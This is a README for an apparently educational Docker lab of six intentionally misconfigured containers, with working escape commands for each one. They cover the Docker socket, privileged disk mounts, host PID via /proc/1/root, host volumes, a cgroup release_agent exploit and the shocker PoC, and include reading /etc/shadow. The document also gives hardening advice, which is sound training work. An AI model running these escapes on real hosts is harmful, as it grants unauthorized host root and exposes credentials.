# Docker Escape Lab

Docker Compose practice environment containing six intentionally misconfigured containers for container escape research and local verification.

<p align="center">
  <img src="https://img.shields.io/badge/Docker-20.10%2B-2496ED?style=for-the-badge&logo=docker&logoColor=white" alt="Docker" />
  <img src="https://img.shields.io/badge/Linux-Kernel_5.x%2B-FCC624?style=for-the-badge&logo=linux&logoColor=black" alt="Linux" />
  <img src="https://img.shields.io/badge/Security-Container_Escape-E95420?style=for-the-badge" alt="Security" />
  <img src="https://img.shields.io/badge/Containers-6-7C3AED?style=for-the-badge" alt="Containers" />
  <img src="https://img.shields.io/badge/License-MIT-success?style=for-the-badge" alt="License MIT" />
</p>

<p align="center"><strong>English</strong> · <a href="README.vi.md">Tiếng Việt</a></p>

> Lab use only. This repository provides intentionally insecure container configurations for security research and training on isolated machines. Never run these techniques against systems without explicit authorization.

## Overview

Each service in `docker-compose.yml` reproduces one common container misconfiguration. Inside every container a landmark file (`/flag1.txt` through `/flag6.txt`) marks the right target, but reading it proves nothing because it lives inside the container. The real objective is the host flag at `/host_flag.txt`, written with mode `600` so only host root can read it. Retrieving that file from inside a container confirms a genuine escape to host root.

| # | Service | Misconfiguration | Breakout vector |
|---|---|---|---|
| 1 | `lab-sock-escape` | `-v /var/run/docker.sock:...` | Spawn a host-mounted container and `chroot` |
| 2 | `lab-privileged-escape` | `privileged: true` | Mount the host block device directly |
| 3 | `lab-pid-escape` | `pid: host` + `SYS_PTRACE` | Traverse host rootfs through `/proc/1/root` |
| 4 | `lab-volume-escape` | `-v /:/host:rw` | Write host cron schedules or SSH authorized keys |
| 5 | `lab-cap-sysadmin-escape` | `cap_add: SYS_ADMIN` (no `privileged`) | Abuse the cgroup v1 `release_agent` |
| 6 | `lab-dac-escape` | `cap_add: DAC_READ_SEARCH` | Read host files via `open_by_handle_at` (shocker) |

## Platform notes

The lab targets a native Linux host. On Windows WSL2 the host reached by every vector is the WSL2 Linux VM, not Windows itself, and Vector 2 does not apply because WSL2 does not expose a host block device such as `/dev/sda`. Vector 5 depends on the host running cgroup v1; check with `stat -fc %T /sys/fs/cgroup` (`cgroup2fs` means cgroup v2, where the `release_agent` path is closed). Vector 2 reads the host disk directly, so the device node varies between SATA/SCSI (`/dev/sda`) and NVMe (`/dev/nvme0n1`); confirm with `lsblk` before mounting. Vector 6 assumes the container shares the host `ext4` filesystem and that `/var/lib/docker` sits on the same filesystem as the host flag.

## Run it yourself

Requirements: Docker and Docker Compose v2+ on a Linux host.

```bash
git clone https://github.com/Khanh1916/docker-escape-lab.git
cd docker-escape-lab
sh scripts/setup.sh
```

`setup.sh` writes the root-only host flag to `/host_flag.txt` (override the path with `HOST_FLAG_PATH`) and starts all six containers. To start the containers without placing the host flag:

```bash
docker compose up -d
```

Confirm that every misconfiguration is active:

```bash
sh scripts/verify_all.sh
```

## Breakout verification

Each vector finishes by reading `/host_flag.txt`, which is unreadable from a container that has not escaped.

### 1. Docker daemon socket

```bash
docker exec -it lab-sock-escape bash
docker run --rm -v /:/host alpine cat /host/host_flag.txt
```

Or drive the daemon directly over the Unix socket when no CLI is present:

```bash
curl -s --unix-socket /var/run/docker.sock http://localhost/version
```

### 2. Privileged container

```bash
docker exec -it lab-privileged-escape bash
lsblk
# Replace the device below with the host root partition shown by lsblk
mkdir -p /mnt/host_disk
mount /dev/sda1 /mnt/host_disk      # or /dev/nvme0n1p1 on NVMe hosts
cat /mnt/host_disk/host_flag.txt
head -n 5 /mnt/host_disk/etc/shadow
```

### 3. Shared host PID namespace

```bash
docker exec -it lab-pid-escape bash
ps aux | head -n 10
ls -la /proc/1/root/
cat /proc/1/root/host_flag.txt
```

### 4. Host volume mount

```bash
docker exec -it lab-volume-escape sh
ls -la /host
cat /host/host_flag.txt
echo "Escaped via volume mount" > /host/tmp/proof_escape.txt
```

### 5. CAP_SYS_ADMIN via cgroup release_agent

This container holds no `privileged` flag and adds a single capability. On a cgroup v1 host, `CAP_SYS_ADMIN` is enough to register a `release_agent` that the kernel executes as root on the host when a cgroup empties.

```bash
docker exec -it lab-cap-sysadmin-escape bash

# Confirm the host uses cgroup v1 (reports "tmpfs"). "cgroup2fs" means this path is closed.
stat -fc %T /sys/fs/cgroup

mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp
mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release

# Resolve the container rootfs path on the host from the overlay upperdir
host_path=$(sed -n 's/.*\bupperdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/exploit" > /tmp/cgrp/release_agent

cat > /exploit <<EOF
#!/bin/sh
cat /host_flag.txt > $host_path/flag_output
EOF
chmod +x /exploit

# Emptying the cgroup triggers release_agent on the host
sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs"
sleep 1
cat /flag_output
```

### 6. CAP_DAC_READ_SEARCH (the "shocker" technique)

This container keeps the default capabilities plus `CAP_DAC_READ_SEARCH`. That capability unlocks `open_by_handle_at()`, which opens a file by its filesystem handle. The handle resolves against the underlying host filesystem rather than the container mount view, so with this capability a process can reach files on the host that were never mounted into the container, and the capability also bypasses file read permission checks.

The proof of concept is the adapted `shocker.c` bundled in [`exploits/`](exploits/). It anchors on a host-backed bind mount (`/etc/hostname`) to obtain a handle on the host filesystem, then walks that filesystem to reach `/host_flag.txt`, which is hardcoded as the target in the PoC. Copy it into the container, compile it (`build-base` is already installed), and run it:

```bash
docker cp exploits/shocker.c lab-dac-escape:/shocker.c
docker exec -it lab-dac-escape sh
cc -Wall -std=c99 -O2 -static -o /tmp/shocker /shocker.c
/tmp/shocker      # takes no argument; press Enter when prompted
```

See [`exploits/README.md`](exploits/README.md) for details.

## Advanced / further challenges

The vectors above are reliable on any suitable host. The following techniques are listed as references rather than live services because each depends on a specific kernel, runc version, or a module build matched to the host, which cannot be reproduced portably inside Compose:

- `CAP_SYS_MODULE`: load a crafted kernel module to run code in ring 0. Requires kernel headers matched to the running host kernel.
- runc `CVE-2019-5736`: overwrite the host `runc` binary from inside a container during `docker exec`. Needs a vulnerable runc (< 1.0-rc6).
- "Leaky Vessels" `CVE-2024-21626`: a leaked file descriptor lets a build or run step escape its mount namespace. Needs a vulnerable runc (< 1.1.12).

## Hardening

Avoid mounting `/var/run/docker.sock` into application or CI containers; use Kaniko or Buildah for rootless builds, or place `tecnativa/docker-socket-proxy` in front to limit access to read-only `GET` endpoints. Block `privileged: true`, drop all capabilities with `--cap-drop=ALL`, and never add `SYS_ADMIN`, `SYS_MODULE`, or `DAC_READ_SEARCH` to an untrusted container. Mount volumes read-only (`:ro`) whenever writes are unnecessary. Enable `userns-remap` in `/etc/docker/daemon.json` (or run Rootless Docker / Podman) alongside `--read-only --tmpfs /tmp`, and keep the host on cgroup v2 so the `release_agent` path stays closed.

## Teardown

```bash
docker compose down
sudo rm -f /host_flag.txt
```

## Walkthrough & License

Full technical write-up: [khanh1916.github.io/notes](https://khanh1916.github.io/notes)

Licensed under the [MIT License](LICENSE).
